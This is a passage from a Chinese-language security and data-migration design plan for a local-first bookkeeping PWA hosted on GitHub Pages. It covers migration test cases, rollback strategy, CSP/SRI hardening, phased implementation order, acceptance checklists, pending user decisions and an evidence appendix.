| M3 | v1 → v2：有数据 | 行数不变；新字段有默认值；旧字段逐字段一致；分类/设置不变 |
| M4 | v1 → v2：空库 | 成功；不报错；新字段默认值 |
| M5 | v1 → v3：直接跳级 | 依次执行 v2/v3 upgrade；数据一致（验证"按顺序执行"） |
| M6 | upgrade 抛错 | 打开失败；DB 仍为 v1；数据完整；阻塞页出现；重试可再跑 |
| M7 | 迁移前安全快照 | 快照存在、可读、内容与迁移前一致 |
| M8 | raw dump 导出 | 各 store 行数与迁移前一致；JSON 可解析 |
| M9 | 旧代码打开新库（VersionError） | 阻塞页；不写数据；raw dump 可用 |
| M10 | versionchange（另一标签页升级） | 本页 close + 提示刷新 |
| M11 | blocked | 提示关闭其它标签页 |
| M12 | 新装后 `ensureDefaults` 幂等 | 连跑两次，分类数不变 |
| M13 | 备份 v1 导入当前应用 | 迁移后全部通过；笔数/内容一致 |
| M14 | 备份 v1 空数组导入 | 允许（UI 强确认语义）；恢复后分类补种 |
| M15 | 备份 v2 导入当前应用 | 直接通过 |
| M16 | 备份 v3（未来版本）导入当前应用 | 拒绝；错误信息含版本号；主库未变 |
| M17 | 备份 v1 缺可迁移字段 | 迁移补默认值后通过；不丢其它字段 |
| M18 | 备份 v1 含非法数据（金额 0） | 迁移后严格校验拒绝；主库未变 |
| M19 | integrity 不匹配 | 拒绝；提示"文件可能已损坏或被修改" |
| M20 | integrity 缺失（v1） | 允许；UI 标注"未经完整性校验" |
| M21 | 超大备份（>10MB / >5 万条） | 超过上限拒绝（配合 D11） |
| M22 | 关库重开 | 迁移结果保留；不重复迁移 |

### 4.6 发布流程与回滚

#### 4.6.1 每次 `DB_VERSION` +1 的发布 checklist

- [ ] 写升级函数 + 默认值回填 + `ensureDefaults` 幂等。
- [ ] 新增夹具与 M3–M12 类测试并全绿。
- [ ] 手工用"上一个正式版本导出的真实备份"导入新版本验证。
- [ ] 手工用"上一个正式版本的浏览器数据"升级验证（至少 iOS + 桌面各一次）。
- [ ] 确认迁移前安全快照生成；确认升级失败阻塞页可导出 raw dump。
- [ ] 发布说明中告知"升级后旧版本将无法打开此设备数据"。
- [ ] 准备回滚方案（见下）。

#### 4.6.2 回滚策略

| 情形 | 做法 |
|---|---|
| 新版本还在部署、未触达用户 | 直接回滚部署（GitHub Pages / 平台重新部署上一版），数据未升级 |
| 已部署但用户尚未打开 | 回滚 + 旧版本带"升级守卫"（见下） |
| 用户已升级、发现严重 bug | **不要发布会清空数据的旧版本**；应前滚修复（发布 v+1 修 bug），旧版本保留阻塞页；必要时在修复版提供 raw dump 导出后由开发者人工修复 |
| 需要强制降级 | 只允许"带 raw dump 导出 + 明确警告"的降级构建；绝不静默降级 |

**升级守卫**（旧版本也必须具备，属于本次交付）：打开数据库时捕获 `VersionError` → 显示"数据已由更新版本升级"阻塞页 + raw dump 导出。这是防止"回滚把用户数据弄丢"的最后一道闸。

### 4.7 函数级改动点

| # | 文件 | 函数/位置 | 改动 | 类型 |
|---|---|---|---|---|
| 1 | `src/repositories/schema.ts`（**新文件**） | `DB_NAME` / `DB_VERSION` / `STORES` / `MIGRATIONS` | 版本与 schema 的单一事实来源 | 新增 |
| 2 | `src/repositories/db.ts` | `constructor`（`:9-16`） | 追加 `version(2)` 模板（真实变更时）；保留 v1 声明；注册 `versionchange` / `blocked` | 修改 |
| 3 | `src/repositories/db.ts` | `initializeDatabase`（`:20-23`） | 改为先 `open`、再事务内 `ensureDefaults`；捕获 ConstraintError | 修改 |
| 4 | `src/repositories/raw-dump.ts`（**新文件**） | `rawDumpDatabase()` / `isRawDump()` | 不依赖 Dexie 的原始导出 | 新增 |
| 5 | `src/services/backup.ts` | `SCHEMA_VERSION`（`:6`） | 改为 `BACKUP_VERSION` + `SUPPORTED_IMPORT_VERSIONS` | 修改 |
| 6 | `src/services/backup.ts` | `validateBackup`（`:86-126`） | 拆出"信封校验"与"内容校验"；版本分派后调用迁移链 | 修改 |
| 7 | `src/services/backup-migrations.ts`（**新文件**） | `migrateBackup(raw)` / `migrateV1toV2` / ... | 纯函数迁移链 + `getBackupVersion` | 新增 |
| 8 | `src/services/backup.ts` | `createBackup`（`:138-141`） | 输出 v2 信封（appVersion/counts/integrity）+ 导出前自校验 | 修改 |
| 9 | `src/services/backup.ts` | 恢复入口 | 使用"迁移后再校验"的新管道；恢复完成调 `ensureDefaults` | 修改 |
| 10 | `src/main.ts` | 启动流程（`:19-22`） | 插入 4.3.5 的引导序列；失败显示阻塞页（组件）而非改写 `#app` 文本 | 修改 |
| 11 | `src/views/StartupErrorView.vue`（**新文件**） | 阻塞页 | 重试 / 导出原始数据 / 说明 | 新增 |
| 12 | `src/domain/types.ts` | 类型区 | `BackupEnvelope` / `RawDump` | 修改 |
| 13 | `tests/unit/migration.test.ts` + `tests/fixtures/backup/*.json`（**新文件**） | — | M1–M22 | 新增 |

### 4.8 验收标准

- [ ] 当前版本在**不改变任何用户数据**的前提下，具备：v1→v2 升级模板、迁移前安全快照、升级失败阻塞页、旧版本降级守卫、raw dump 导出。
- [ ] v1 备份在升级后的应用**100% 可导入**（夹具 M13/M14/M17 通过）。
- [ ] 高版本备份被拒绝且不写库（M16），错误信息含版本号与"请更新应用"。
- [ ] 迁移测试 M1–M22 全部通过；`npm test` 无回归。
- [ ] 手工验证：用上一版真实浏览器数据升级一次（iOS + 桌面），账本笔数/合计不变。
- [ ] 阻塞页在升级失败时可导出 raw dump，且导出内容与迁移前一致（M6/M8）。
- [ ] 发布 checklist（4.6.1）归档到发布 PR 描述。

---

## 5. 组合后的实施顺序与依赖

### 5.1 阶段表

| 阶段 | 内容 | 交付物 | 依赖 | 预估 | 完成标志（Exit） |
|---|---|---|---|---|---|
| **P0** | D5 基线 ③：meta CSP（production 注入）、SRI 插件、零第三方审查、README/设置页风险披露 | `vite.config.ts` 插件、`index.html` 构建注入、风险文案 | 无 | 0.5 人日 | 构建后控制台无 CSP 违规；SW/离线可用；inline script 被拒；线上 headers 仍无 CSP（记录） |
| **P1** | D2：安全快照 + 撤销 + 多标签刷新提示 | 安全库、编排函数、3 个 UI 面、测试 | P0 可并行（文件不冲突，见 5.3） | 1.5–2 人日 | §2.8 全绿；iPhone 手工 5 步通过 |
| **P2** | D3：导出阶梯 + 回读验证 + 备份状态行 | export.ts、settings-export.ts、ExportSheet、测试、真机矩阵 | P1 的 `storage-meta.ts` 可先由 P1 建好；建议 P1 后做 | 2–3 人日 | §3.9 全绿；iOS 18 + iOS 26/27 各一台真机通过 |
| **P3** | D5 目标态：拍板 ② / ⑤（或 ①）→ 迁移向导 + legacy 清理页 + origin 切换 | 迁移面板、legacy 页面、新 origin 部署 | P2（可验证导出是迁移前提） | 1–3 人日 + 迁移窗口 | §1.10.5 M1–M10 全通过 |
| **P4** | D4：迁移基础设施 + v1 备份前向兼容 + 测试夹具 | schema.ts、raw-dump.ts、backup-migrations.ts、阻塞页、M1–M22 | P1（复用安全库做迁移前快照）；建议在 P3 前后均可，但**必须在任何 schema v2 之前** | 2–3 人日 | §4.8 全绿；真实旧数据升级演练通过 |
| **P5** | （可选，Phase 2）D5-④ 应用层加密 | — | P3 + P4 | 5–10 人日 | 另立设计 |

### 5.2 依赖图

```text
P0 (D5-③ CSP/SRI) ──────────────────────────────┐
                                                  │
P1 (D2 安全快照/撤销) ──┬──> P4 (D4 迁移前快照复用) │
        │               │                          │
        └──> P2 (D3 导出/验证) ──> P3 (D5 换 origin + 迁移) ──> 线上新 origin
                                                  │
                                          P5 (④ 加密，可选)
```

关键依赖说明：

- **P3 必须在 P2 之后**：换 origin 需要"可验证的导出"作为迁移前提；否则迁移过程本身会造成数据丢失。
- **P4 必须在任何 schema v2 之前**：如果先做 P3 再做 P4，只要 P3 不涉及 schema 变更就是安全的；但下一版若改 schema 而 P4 未完成，就会触发 4.2 的风险。
- **P1/P2 可以并行**：文件重叠仅 `src/services/backup.ts`、`src/views/SettingsView.vue`、`src/domain/types.ts`，建议同一人顺序做，或按 5.3 拆 scope。

### 5.3 文件写作用域拆分（多人/多 agent 并行时用）

| 阶段 | 独占写入范围 | 与其他阶段的冲突点 |
|---|---|---|
| P0 | `vite.config.ts`、`index.html`、`public/`（SRI 无需改 public） | 与 P3 的 `base`/`_headers` 改动冲突 → P0 先做，P3 再改 |
| P1 | `src/services/safety-backup.ts`、`src/views/settings-restore.ts`、`src/services/storage-meta.ts` | 与 P2 共用 `storage-meta.ts`；与 P2/P4 共用 `src/services/backup.ts` |
| P2 | `src/services/export.ts`、`src/views/settings-export.ts` | 与 P1 共用 `SettingsView.vue`、`backup.ts`、`types.ts` |
| P3 | `vite.config.ts`（base/manifest）、`public/404.html`、`public/_headers`、`README.md`（若用户允许）、legacy 仓库 | 与 P0 的 `vite.config.ts` 冲突（顺序执行） |
| P4 | `src/repositories/schema.ts`、`raw-dump.ts`、`backup-migrations.ts`、`src/main.ts`、`tests/fixtures/` | 与 P1 共用 `src/main.ts`（启动序列）→ P1 先落 `prune`，P4 再插引导序列 |

> 纪律：`src/services/backup.ts` 与 `src/views/SettingsView.vue` 是三个阶段的公共文件，**不要并行改**；建议按 P1 → P2 → P4 顺序，每次改完先跑 `npm test`。

### 5.4 阻塞与风险

| 风险 | 影响 | 应对 |
|---|---|---|
| 用户在 P3 决策前不定 origin 方案 | D5 只能停在 ③，长期风险仍在 | 先做 P0 + 签 §1.13 接受书；P3 排期可延后但需设复核日期 |
| 无 iPhone 真机 | D3 的 #1 验收无法完成，P3 不宜启动 | 借/买测试机，或用 iPhone 12 最低要求；**不接受** "桌面模拟通过"代替 |
| ⑤ 需要托管账号/CI 改造 | 部署链变更可能拖期 | 先做 ②（零外部依赖），⑤ 作为增强；或 ⑤ 先用手动部署验证再自动化 |
| origin 迁移窗口管理 | 新旧两站并存 → 数据分叉 | 严格按 1.10.2/1.10.4：旧站切换为"只读迁移页"，禁止继续记账 |
| 迁移测试夹具不足 | D4 上线后才发现升级问题 | P4 的 M1–M22 作为门禁；没有夹具不发布 schema 变更 |

---

## 6. 验收清单（可勾选）

### 6.1 D5（同源边界）

- [ ] **决策已记录**：选择 ③ / ② / ⑤ / ①（§7.1），并写明理由与日期。
- [ ] 若选 ③：§1.13 风险接受书已签署；README/设置页已如实披露同源风险；承诺"不再新增同源 Pages 站点"的运维约束已写入文档。
- [ ] 若选 ②/⑤/①：新 origin 与 `mycherish.github.io` 不同（打印 `location.origin` 比对）；旧 origin 数据迁移完成（§1.10.5 M1–M10）。
- [ ] 账本页响应头/文档中可见 CSP：③/② 为 meta；⑤ 为响应头且含 `frame-ancestors`。
- [ ] 生产构建注入 CSP 后：控制台无违规、PWA 可注册、离线可用、深链可打开。
- [ ] 手动验证 CSP 生效：在控制台执行 inline script 被拒；尝试 `fetch('https://example.com')` 被 `connect-src` 拒。
- [ ] SRI：entry JS/CSS 带 `integrity`；篡改缓存中的 JS 后页面拒绝执行（DevTools 手工验证）。
- [ ] 全仓库无第三方脚本/统计/评论/CDN；`grep -RIn "https://" src public` 仅命中无害内容（构建产物除外）。
- [ ] 迁移成功后旧 origin 备份页保留 ≥30 天；旧 origin 数据可由 legacy 页清除。

### 6.2 D2（恢复安全网）

- [ ] 恢复前必须生成安全快照（非空库），失败则中止且主库零变化。
- [ ] 撤销在"立即"与"刷新后"都可用且逐字段一致。
- [ ] 最多 3 份 / 30 天 / 超限淘汰策略生效。
- [ ] 主库 schema 仍为 v1（未新增 store）。
- [ ] 设置页可见"安全快照"列表（恢复/下载/删除）。
- [ ] 恢复/撤销后其它标签页出现刷新提示。
- [ ] 相关单测 S1–S14 通过；`npm test` 无回归。

### 6.3 D3（导出与验证）

- [ ] iOS Safari + 主屏幕 standalone 各完成 3 次可验证备份（分享保存 → 回读哈希一致）。
- [ ] 取消分享显示"已取消"，无成功文案。
- [ ] 无分享能力时自动降级，状态不高于"已发起下载/已复制"。
- [ ] "验证备份"三态正确（通过 / 内容不一致 / 非有效备份）。
- [ ] 设置页备份状态行正确（从未/待验证/已验证/超过 30 天）。
- [ ] 文件名为本地日期；revoke 延迟；有 try/catch。
- [ ] 单测 E1–E13 通过；零新依赖。

### 6.4 D4（迁移）

- [ ] v1 备份在新版可导入（夹具 M13/M14/M17）。
- [ ] 高版本备份被拒且不写库（M16）。
- [ ] 升级失败阻塞页 + raw dump 可用（M6/M8）。
- [ ] 旧版本打开新库显示阻塞页，不写数据（M9）。
- [ ] 迁移测试 M1–M22 全绿；真实旧数据升级演练通过（iOS + 桌面）。
- [ ] 每次 DB_VERSION +1 的发布 checklist 已归档。

### 6.5 全局回归（每次发布）

- [ ] `npm test` 全绿；`npm run build` 通过。
- [ ] PWA：离线壳、更新提示、深链恢复、manifest/scope 正确。
- [ ] 数据：新增/编辑/删除/月度列表/统计/导出/恢复 全路径手测。
- [ ] 安全：无新增网络请求（DevTools Network 过滤）；无新增依赖；无第三方脚本。
- [ ] 文档：README 的数据与隐私段与实现一致（不再出现"绝对安全"式表述）。

---

## 7. 决策点（需要用户拍板）

### 7.1 阻塞项（必须回复，否则 P3 无法开工）

| # | 决策 | 选项 | 推荐 | 影响面 | 回复格式示例 |
|---|---|---|---|---|---|
| **DEC-1** | D5 目标态选哪个 | ③ 保持现状 / ② 独立组织 / ⑤ 换托管 / ① 自定义域名 | **⑤**（零现金 + 完整响应头）；次选 **②**；③ 只能作临时基线 | 是否换 origin、是否数据迁移、是否改部署栈 | "选 ⑤" / "选 ②" |
| **DEC-2** | 是否允许创建新 GitHub 组织并转移 `caelum-ledger` 仓库 | 允许 / 不允许 | 允许（② 的前提） | 仓库地址、Actions、Pages、README 链接 | "允许" |
| **DEC-3** | 是否允许在旧账号下新建一个 **legacy 迁移仓库**（仅用于旧 origin 的数据导出/清理，不改博客仓库） | 允许 / 不允许 | 允许（否则旧 origin 数据无法清理） | 旧 origin 清理能力、迁移验收 M7 | "允许" |
| **DEC-4** | 是否接受"托管从 GitHub Pages 换成 Cloudflare Pages"（⑤ 的前提，需改 `AGENTS.md` 的部署约束） | 接受 / 不接受 | 接受（换来完整 CSP 响应头） | 部署链、托管商依赖、CI | "接受" / "不接受" |
| **DEC-5** | 是否购买域名（① 的前提） | 买 / 不买 / 以后再买 | 若预算允许：买（与 ⑤ 组合，长期最优）；否则不买 | 成本、origin 是否一步到位 | "买，预算 ¥__/年" |

> **DEC-1..4 有内部依赖**：选 ⑤ 需要 DEC-4 通过；选 ② 需要 DEC-2；任何换 origin 方案都需要 DEC-3（清理旧数据）与一次数据迁移（用户本人操作）。若都不允许 → 只能 ③ + 风险接受书。

### 7.2 可延后项（不阻塞开工，但影响 UI/体验）

| # | 决策 | 选项 | 推荐 | 说明 |
|---|---|---|---|---|
| DEC-6 | 安全快照保留策略 | 3 份/30 天（推荐）/ 5 份/90 天 / 仅会话 | 3 份/30 天 | 存储占用与撤销窗口的平衡 |
| DEC-7 | 恢复确认强度 | 现状（点确认）/ 长按 1.5s / 输入"覆盖" | 长按（防误触 + 降低点击劫持） | 与 05-components 的 ConfirmSheet 规范协调 |
| DEC-8 | 导出交互改为两次点击（先摘要、再分享） | 接受 / 不接受（直接分享） | 接受 | 分享必须保留用户手势；两次点击换可靠性 |
| DEC-9 | 是否允许在设置页显示"未经完整性校验"等技术措辞 | 允许 / 换成更口语的中文 | 换成口语（"未验证"） | 文案由 06-pages 定 |
| DEC-10 | D5-④ 应用层加密是否进 Phase 2 | 进 / 不进 / 待定 | 待定（先完成 origin 隔离） | 5–10 人日；忘口令丢数据风险 |

### 7.3 如果 7 天内不拍板：默认动作

1. 执行 **P0（D5-③ CSP/SRI/零第三方/风险披露）**——不需要决策，风险只降不升。
2. 执行 **P1（D2）** 与 **P2（D3）**——不需要决策，直接降低"数据丢了"的概率。
3. 执行 **P4（D4）** 的模板与测试夹具——不需要决策，为下一次升级兜底。
4. **不启动 P3**（换 origin 与迁移），并在本文件 §1.13 记录"风险已接受，复核日期 = ______"。
5. 复核触发条件（任一满足即重新评估）：账号下新增任何 Pages 站点 / 博客引入第三方脚本或评论 / 账本开始有第二个真实用户 / 发生同源安全事件。

---

## 附录 A：证据索引（可复核）

### A.1 线上实测（2026-12-13 09:49–09:52 Asia/Shanghai，本机网络）

| 项 | 命令/地址 | 结果 |
|---|---|---|
| 博客根 | `GET https://mycherish.github.io/` | 200；Hugo 0.136.4；无 SW 注册；外链仅 github.com / gohugo.io / creativecommons.org（无外链脚本、无统计、无评论） |
| 中文 sitemap | `GET /zh-cn/sitemap.xml` | 49 条 `<loc>` |
| 英文 sitemap | `GET /en/sitemap.xml` | 6 条 `<loc>` |
| 账本 | `GET /caelum-ledger/` | 200；index.html 无 CSP meta（`grep -i content-security-policy` 命中 0） |
| 账本 manifest | `GET /caelum-ledger/manifest.webmanifest` | `scope:"/caelum-ledger/"`、`start_url:"/caelum-ledger/"` |
| 同源子站 | `/caelum-orbis/`、`/brew-manager/`、`/m1-mac-docker-compose-dnmp/`、`/dsh-deepseek-companion/`、`/products/cealum-tint/`、`/products/openclaw-coralui/`、`/products/deepseek-companion/`、`/games/`、`/games/mario/` | 全部 200 text/html |
| 根 scope SW | `GET /sw.js` | 404（当前无根 scope SW） |
| 账本响应头 | `HEAD /caelum-ledger/` | 无 CSP / XFO / Referrer-Policy / Permissions-Policy；有 `strict-transport-security`、`access-control-allow-origin: *` |
| 仓库清单 | `GET https://api.github.com/users/mycherish/repos?per_page=100` | 39 个公开仓库；`has_pages=true` 3 个（`mycherish.github.io`、`caelum-ledger`、`dsh-deepseek-companion`） |
| 博客 manifest | `GET /site.webmanifest` | `start_url:"/"`、`display:"minimal-ui"` |

### A.2 代码证据（现状）

| 主题 | 位置 |
|---|---|
| 数据库名/schema/初始化 | `src/repositories/db.ts:9-23` |
| 备份格式与校验 | `src/services/backup.ts:5-6,44-126` |
| 恢复事务（覆盖式） | `src/services/backup.ts:143-157` |
| 导出读取非事务 | `src/services/backup.ts:138-141`（D6） |
| 下载实现 | `src/services/backup.ts:159-162` |
| 恢复 UI/确认/计数 | `src/views/SettingsView.vue:52-69,102-112` |
| 备份 UI 与无条件成功文案 | `src/views/SettingsView.vue:19-24` |
| 初始化失败文案 | `src/main.ts:19-22` |
| 类型定义 | `src/domain/types.ts:1-28` |
| 现有测试 | `tests/unit/backup.test.ts`（18 例）、`tests/unit/ledger.test.ts`、`tests/unit/record-save.test.ts` 等 |
| Dexie API 证据 | `node_modules/dexie/dist/dexie.d.ts:801-806` |

### A.3 外部来源（本次抓取）

- [GitHub Docs: What is GitHub Pages](https://docs.github.com/en/pages/getting-started-with-github-pages/what-is-github-pages)（用户/组织站点 vs 项目站点、默认地址）
- [GitHub Docs: About custom domains and GitHub Pages](https://docs.github.com/en/pages/configuring-a-custom-domain-for-your-github-pages-site/about-custom-domains-and-github-pages)（"a custom domain for a user site ... will be used for all project sites owned by the same account"）
- [MDN: Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy)（scheme/host/port；仅路径不同仍同源）
- [MDN: IndexedDB API](https://developer.mozilla.org/en-US/docs/Web/API/IndexedDB_API)（follows same-origin policy）
- [MDN: meta http-equiv](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/meta/http-equiv)（meta CSP 为"当前页面"定义策略）
- [MDN: CSP frame-ancestors](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/frame-ancestors)（"This directive is not supported in the `<meta>` element"）
- [MDN: Navigator.share](https://developer.mozilla.org/en-US/docs/Web/API/Navigator/share)（secure context、files、AbortError/NotAllowedError）
- [MDN: Navigator.canShare](https://developer.mozilla.org/en-US/docs/Web/API/Navigator/canShare)
- [MDN: Window.showSaveFilePicker](https://developer.mozilla.org/en-US/docs/Web/API/Window/showSaveFilePicker)（Safari 不支持）
- [Cloudflare Pages: Headers](https://developers.cloudflare.com/pages/configuration/headers/)（`_headers` 可覆盖/新增静态资源响应头）
- 内部：[02-ios-compat.md](02-ios-compat.md) §3.6 #42（SW）、#45（ITP 7 天规则与主屏例外）、#46（persist 15.2+）、#47（estimate 17+）

### A.4 本轮未验证项（如实列出）

- iPhone 真机上的 `<a download>` / 分享面板 / standalone 行为（本环境无真机）——已转为运行时探测 + 真机验收任务。
- GitHub Pages 自定义域名生效后旧 URL 是否 301 重定向（需切换时实测）。
- Cloudflare Pages 在本项目的构建/部署细节（Node 版本、wrangler 权限）——需实施时验证。
- 迁移后 `pages.dev` 免费子域在中国大陆网络的可达性（用户体验风险，需实测）。

---

## 附录 B：术语表

| 术语 | 含义 |
|---|---|
| origin | 协议 + host + 端口；本文件的核心边界 |
| 同源 | 两个 URL 的 origin 相同；同源页面可互访 DOM 与存储 |
| fail-closed | 安全前置条件不满足时**中止**危险操作，而不是继续 |
| 安全快照 | 恢复/迁移前对当前三表的一致性副本，存于独立库 |
| 回读校验 | 用户重新选中导出的文件，应用计算哈希并与导出时比对 |
| raw dump | 不经过 Dexie、直接通过 `indexedDB` 导出全部 store 的原始数据 |
| RPO / RTO | 恢复点目标 / 恢复时间目标；本方案把"误覆盖"的 RTO 降到一次点击 |
| SRI | Subresource Integrity，子资源完整性 |
| 前向兼容 | 新版本应用能读旧版本数据/备份 |

---

## 附录 C：本文件的边界声明

1. **本轮只写 `design/phase-1.3/07-security-plan.md` 一个文件**；未修改 `src/`、`public/`、`package.json`、`vite.config.ts`、`index.html`、`tests/` 或其它 design 文件。
2. **未安装依赖、未执行 git add/commit/push、未部署、未改数据库 schema**。
3. **未运行 `npm test` / `npm run build`**（设计文档阶段不改代码）；现有测试状态引用 01-audit 的记录（7 个测试文件 / 52 用例通过）。
4. 文中所有代码块都是**设计模板/伪代码**，不是已落地实现；函数名与文件路径是实现约定，最终以实现者评审为准。
5. 平台行为凡标注【未验证】的，必须在实施阶段用真机或线上实测回填；**不得把未验证写成已完成**。
6. 本文件的"现状"以 2026-12-13 的仓库 HEAD `a5e3cac` 与线上站点为准；如后续代码变化，需同步复核 file:line。
